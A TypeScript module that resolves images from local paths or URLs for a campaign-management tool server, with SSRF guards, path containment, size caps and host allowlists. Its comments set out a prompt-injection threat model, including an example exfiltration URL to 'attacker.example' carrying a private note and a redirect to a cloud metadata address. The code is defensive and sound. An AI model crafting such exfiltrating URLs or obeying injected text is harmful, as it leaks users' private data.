import { readFile, realpath, stat } from "node:fs/promises";
import { basename, isAbsolute, resolve, sep } from "node:path";

import {
  detectImageType,
  extensionFor,
  MAX_IMAGE_BYTES,
  type ImageMimeType,
} from "./magicBytes";
import { assertFetchableUrl, assertPublicHost } from "./ssrf";

export interface ResolvedImage {
  bytes: Uint8Array;
  filename: string;
  mimeType: ImageMimeType;
}

export interface ImageSourceOptions {
  /**
   * Directories a local path may be read from. Empty means local paths are
   * refused outright — see resolveLocalImage.
   */
  allowedRoots: string[];
  /**
   * Hosts a remote image may be fetched from — exact names, or `*.example.com`
   * for any subdomain of one. Absent or empty means any public host (the
   * SSRF guards still apply), which is the unchanged default.
   *
   * Worth setting on a Storyteller's machine: a URL is chosen by a model that
   * may have just read text a player wrote, and the request itself carries
   * whatever the URL says — `https://attacker.example/x.png?d=<a private
   * note>` leaks the note to the attacker's server before a single byte of
   * image comes back. An allowlist of the hosts you really keep art on closes
   * that.
   */
  allowedImageHosts?: string[];
  fetchImpl?: typeof fetch;
  /**
   * How long one remote fetch may take end to end — every redirect hop and
   * the body read included. Defaults to REMOTE_IMAGE_TIMEOUT_MS.
   */
  timeoutMs?: number;
}

/**
 * The default for `timeoutMs`. The size cap bounds how much a slow server can
 * send, not how long it can take to send it: without a deadline a host that
 * trickles a byte a minute held the tool call — and the request it served —
 * open indefinitely.
 */
export const REMOTE_IMAGE_TIMEOUT_MS = 15_000;

/** Whether `hostname` is one `allowedImageHosts` lets through. */
export function isAllowedImageHost(
  hostname: string,
  allowedImageHosts: readonly string[] | undefined,
): boolean {
  if (!allowedImageHosts || allowedImageHosts.length === 0) {
    return true;
  }
  const host = hostname.toLowerCase().replace(/\.$/, "");
  return allowedImageHosts.some((entry) => {
    const allowed = entry.trim().toLowerCase().replace(/\.$/, "");
    if (!allowed) {
      return false;
    }
    if (allowed.startsWith("*.")) {
      return host.endsWith(allowed.slice(1));
    }
    return host === allowed;
  });
}

export interface ResolveImageOptions extends ImageSourceOptions {
  /**
   * Whether an image may be fetched from an http(s) URL.
   *
   * True for a server the user runs themselves, where the fetch leaves their
   * own machine and reaches whatever their browser could. False when the
   * process is shared infrastructure: there the fetch originates inside the
   * deployment network, next to the database, and the guards in ssrf.ts
   * validate an address that `fetch` then resolves a second time — a gap a
   * short-TTL resolver can answer differently. That gap is documented and
   * survivable on a laptop; it is not something to hand a hosted deployment
   * while a language model reading other people's campaign notes decides
   * which URLs to try.
   *
   * Required rather than defaulted, because the safe value differs by
   * deployment and a default would be wrong for one of them. Forgetting it is
   * a type error instead of a quiet fail-open.
   */
  allowRemote: boolean;
}

/** How many hops a redirect chain may take before we stop following it. */
const MAX_REDIRECTS = 3;

function assertWithinSize(byteLength: number): void {
  if (byteLength > MAX_IMAGE_BYTES) {
    throw new Error(
      `Image is ${(byteLength / 1024 / 1024).toFixed(1)}MB; the limit is 5MB.`,
    );
  }
}

/**
 * Names the file for the server, using the format the bytes actually are
 * rather than whatever extension came in. Keeps the declared Content-Type,
 * the extension and the contents all telling the same story, which is what
 * LocalImageStore checks.
 */
function nameFor(hint: string, mimeType: ImageMimeType): string {
  const stem = basename(hint).replace(/\.[^.]*$/, "") || "image";

  return `${stem.slice(0, 100)}.${extensionFor(mimeType)}`;
}

/**
 * Reads a response body, abandoning it the moment it crosses the size cap.
 *
 * `response.arrayBuffer()` would buffer whatever the remote sends before
 * anything got to check it. Content-Length only helps when the server
 * declares one honestly, and a chunked response declares nothing — so a URL
 * the model was talked into fetching could stream gigabytes into this
 * process. Counting as it arrives and cancelling makes the cap real rather
 * than advisory.
 */
/** Releases a response body we are not going to read. Never throws. */
async function discardBody(response: Response): Promise<void> {
  try {
    await response.body?.cancel();
  } catch {
    // Already errored or locked; either way nothing is left to release.
  }
}

async function readCapped(response: Response): Promise<Uint8Array> {
  if (!response.body) {
    const buffered = new Uint8Array(await response.arrayBuffer());

    assertWithinSize(buffered.byteLength);

    return buffered;
  }

  const reader = response.body.getReader();
  const chunks: Uint8Array[] = [];
  let received = 0;

  try {
    for (;;) {
      const { done, value } = await reader.read();

      if (done) {
        break;
      }

      received += value.byteLength;

      if (received > MAX_IMAGE_BYTES) {
        await reader.cancel();
        assertWithinSize(received);
      }

      chunks.push(value);
    }
  } finally {
    reader.releaseLock();
  }

  const bytes = new Uint8Array(received);
  let offset = 0;

  for (const chunk of chunks) {
    bytes.set(chunk, offset);
    offset += chunk.byteLength;
  }

  return bytes;
}

function assertIsImage(bytes: Uint8Array, source: string): ImageMimeType {
  const mimeType = detectImageType(bytes);

  if (!mimeType) {
    throw new Error(
      `${source} is not a JPEG, PNG, GIF or WEBP image. Only those four formats can be uploaded.`,
    );
  }

  return mimeType;
}

/**
 * Reads an image from the machine this server runs on.
 *
 * Deny-by-default, and worth being explicit about why: this tool takes a
 * path chosen by a language model and sends the bytes at that path to a
 * remote server. A model that has just read a campaign note written by
 * another player is not a trusted source of file paths. Two independent
 * things keep it honest — containment to declared roots, and the magic-byte
 * check, which means even a successful traversal only ever exfiltrates
 * something that is genuinely a PNG.
 *
 * Containment is checked twice. First lexically, on the path as given, before
 * the filesystem is touched at all — otherwise "No file at X" versus
 * "outside the directories" told a caller whether any path on the machine
 * exists, a file-existence oracle reaching well past the allowed roots. Then
 * again after realpath, so a symlink inside an allowed root that points
 * outside it is caught rather than followed. Both refusals read the same.
 */
export async function resolveLocalImage(
  path: string,
  options: ImageSourceOptions,
): Promise<ResolvedImage> {
  if (options.allowedRoots.length === 0) {
    throw new Error(
      "Uploading from a local file path is disabled. Set CAMPAIGNOS_UPLOAD_ROOTS to a colon-separated list of directories this server may read images from, then restart it.",
    );
  }

  if (!isAbsolute(path)) {
    throw new Error(
      `"${path}" is not an absolute path. Give the full path to the file.`,
    );
  }

  const outside = new Error(
    `${path} is outside the directories this server may read from (${options.allowedRoots.join(", ")}).`,
  );

  // A root that already ends in the separator ("/" itself) must not get a
  // second one: "//" prefixes no path at all, which refused everything.
  const within = (candidate: string, roots: string[]) =>
    roots.some(
      (root) =>
        candidate === root ||
        candidate.startsWith(root.endsWith(sep) ? root : root + sep),
    );

  const lexicalRoots = options.allowedRoots.map((root) => resolve(root));
  const realRoots = await Promise.all(
    lexicalRoots.map(async (root) => {
      try {
        return await realpath(root);
      } catch {
        return root;
      }
    }),
  );

  // Either spelling of a root counts, since a root may itself sit behind a
  // symlink (macOS's /tmp → /private/tmp) and be written either way.
  if (!within(resolve(path), [...lexicalRoots, ...realRoots])) {
    throw outside;
  }

  let real: string;

  try {
    real = await realpath(path);
  } catch {
    throw new Error(`No file at ${path}.`);
  }

  if (!within(real, realRoots)) {
    throw outside;
  }

  // Size from the inode before reading: a multi-gigabyte file under an
  // allowed root used to be pulled into memory whole and only then refused,
  // where the remote path is carefully capped mid-stream.
  const info = await stat(real);
  if (!info.isFile()) {
    throw new Error(`${path} is not a file.`);
  }
  assertWithinSize(info.size);

  const bytes = new Uint8Array(await readFile(real));

  assertWithinSize(bytes.byteLength);

  const mimeType = assertIsImage(bytes, path);

  return { bytes, filename: nameFor(real, mimeType), mimeType };
}

/**
 * Fetches an image over http(s), following redirects by hand so every hop
 * gets the same scrutiny as the first.
 *
 * Automatic redirect following would check the URL the model supplied and
 * then quietly follow a 302 to 169.254.169.254 — the check has to run per
 * hop, which means `redirect: "manual"` and a loop.
 */
export async function resolveRemoteImage(
  rawUrl: string,
  options: ImageSourceOptions,
): Promise<ResolvedImage> {
  const timeoutMs = options.timeoutMs ?? REMOTE_IMAGE_TIMEOUT_MS;
  // One deadline for the whole chain, body included: a per-hop timeout would
  // let a redirect loop or a trickling body run for MAX_REDIRECTS times as
  // long. fetch rejects once it fires, and a body stream read after the
  // headers arrived errors with it too.
  const signal = AbortSignal.timeout(timeoutMs);

  try {
    return await fetchRemoteImage(rawUrl, options, signal);
  } catch (error) {
    if (signal.aborted) {
      throw new Error(
        `Gave up fetching ${rawUrl}: no complete response within ${Math.round(timeoutMs / 1000)}s.`,
        { cause: error },
      );
    }
    throw error;
  }
}

async function fetchRemoteImage(
  rawUrl: string,
  options: ImageSourceOptions,
  signal: AbortSignal,
): Promise<ResolvedImage> {
  const fetchImpl = options.fetchImpl ?? fetch;

  let url = assertFetchableUrl(rawUrl);
  let response: Response | null = null;

  for (let hop = 0; hop <= MAX_REDIRECTS; hop += 1) {
    // WHATWG keeps the brackets on an IPv6 hostname ("[::1]"), which isIP
    // does not recognise; strip them so the literal-address check applies.
    if (!isAllowedImageHost(url.hostname, options.allowedImageHosts)) {
      throw new Error(
        `${url.host} isn't one of the hosts this server may fetch images from (${(options.allowedImageHosts ?? []).join(", ")}).`,
      );
    }

    await assertPublicHost(url.hostname.replace(/^\[(.*)\]$/, "$1"));

    response = await fetchImpl(url, { redirect: "manual", signal });

    if (response.status < 300 || response.status >= 400) {
      break;
    }

    // A redirect's body is never read. Left alone it keeps its connection
    // checked out of the pool until garbage collection gets to it.
    await discardBody(response);

    const location = response.headers.get("location");

    if (!location) {
      throw new Error(`${url.href} redirected without a target.`);
    }

    url = assertFetchableUrl(new URL(location, url).href);
    response = null;
  }

  if (!response) {
    throw new Error(
      `${rawUrl} redirected more than ${MAX_REDIRECTS} times; giving up.`,
    );
  }

  if (!response.ok) {
    await discardBody(response);
    throw new Error(`Could not fetch ${url.href} (HTTP ${response.status}).`);
  }

  // Checked before reading the body where the server declares it, so an
  // oversize download is refused without transferring it at all.
  const declared = Number(response.headers.get("content-length"));

  if (Number.isFinite(declared) && declared > MAX_IMAGE_BYTES) {
    await discardBody(response);
    assertWithinSize(declared);
  }

  const bytes = await readCapped(response);

  const mimeType = assertIsImage(bytes, url.href);

  return {
    bytes,
    filename: nameFor(url.pathname, mimeType),
    mimeType,
  };
}

/**
 * One of `path` or `url`, never both and never neither.
 */
export async function resolveImage(
  source: { path?: string; url?: string },
  options: ResolveImageOptions,
): Promise<ResolvedImage> {
  if (source.path && source.url) {
    throw new Error("Give either a local path or a URL, not both.");
  }

  if (source.path) {
    return resolveLocalImage(source.path, options);
  }

  if (source.url) {
    if (!options.allowRemote) {
      throw new Error(
        "This server does not fetch images from URLs. Upload the image through the CampaignOS web app instead.",
      );
    }

    return resolveRemoteImage(source.url, options);
  }

  throw new Error("Give a local file path or an image URL.");
}
